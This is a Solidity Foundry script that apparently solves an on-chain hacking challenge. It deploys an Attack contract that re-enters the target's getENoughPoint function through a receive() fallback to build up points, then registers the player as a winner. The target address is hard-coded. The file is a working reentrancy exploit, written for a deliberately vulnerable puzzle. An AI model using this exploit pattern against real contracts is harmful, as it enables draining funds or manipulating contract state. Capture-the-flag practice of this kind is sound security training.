//SPDX-License-Identifier: UNLICENSED

pragma solidity 0.8.13;

import {Script, console} from "forge-std/Script.sol";

interface IChallenge {
    function passKey(uint8 _key) external;
    function getENoughPoint(string memory _name) external;
    function addYourName() external;
    function getAllwiners() external view returns (string[] memory _names);
    function userPoint(address) external view returns (uint256);
    function Names(address) external view returns (string memory);
}

contract Attack {
    IChallenge public target;
    uint256 public reentryCount;


    constructor(address _target) {
        target = IChallenge(_target);
    }

    function attack(string calldata _name, uint256 loops) external {
        reentryCount = loops; //25
        target.getENoughPoint(_name);
    }

    receive() external payable {
        if (reentryCount > 0) {
            reentryCount--;
            // Reenter the vulnerable function. tx.origin remains the EOA that initiated the attack/tx
            target.getENoughPoint("H4ck3d");
        }
    }
}

contract ChallengeTwoScript is Script {
    IChallenge public target;
    Attack public attacker;

    function run() public {
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        address player = vm.addr(privateKey);
        target = IChallenge(0xF7D81431070e1efcF05EF8d69a17Be7daE90839f);

        vm.startBroadcast(privateKey);
        
        console.log("===== Starting Challenge Two Hack =====");

        attacker = new Attack(address(0xF7D81431070e1efcF05EF8d69a17Be7daE90839f));

        //Pass stage one
        console.log("\n ==== Step One Passing Stage One ====");
        target.passKey(33);

        //Check Initial Stage
        console.log("\n ==== Step One Checking Initial Stage ====");
        console.log("Initial Name: ", target.Names(player)); //empty
        console.log("Initial Point: ", target.userPoint(player)); // 0

        //Pass Stage Two
        console.log("\n ==== Step Two Passing Stage Two ====");
        attacker.attack("H4ck3d", 24);

        //Check result after hack
        console.log("\n ==== Step Two Checking Result ====");
        console.log("Final Name: ", target.Names(player)); //H4ck3d
        console.log("Final Point: ", target.userPoint(player)); // 25


        //Complete the Challenge
        console.log("\n ==== Step Three Completing Challenge ====");
        target.addYourName();
        string[] memory winners = target.getAllwiners();
        console.log("Winners List: ");
        for (uint i = 0; i < winners.length; i++) { 
            console.log("Champion ", i + 1, ": ", winners[i]);
        }

        console.log("Challenge Completed!!");



        vm.stopBroadcast();
    }


}



//  Admin Address: 0x51816a1b29569fbB1a56825C375C254742a9c5e1
//   VaultTokens deployed at: 0x1F75cdb5c9F0513Cea9F3E8aaB9F3B49cedB405b
//   Factory deployed at: 0x57194636816DdB2B0B0c257E679Db8553CeEDfa2
//   Factory VT balance: 5000000000000000000000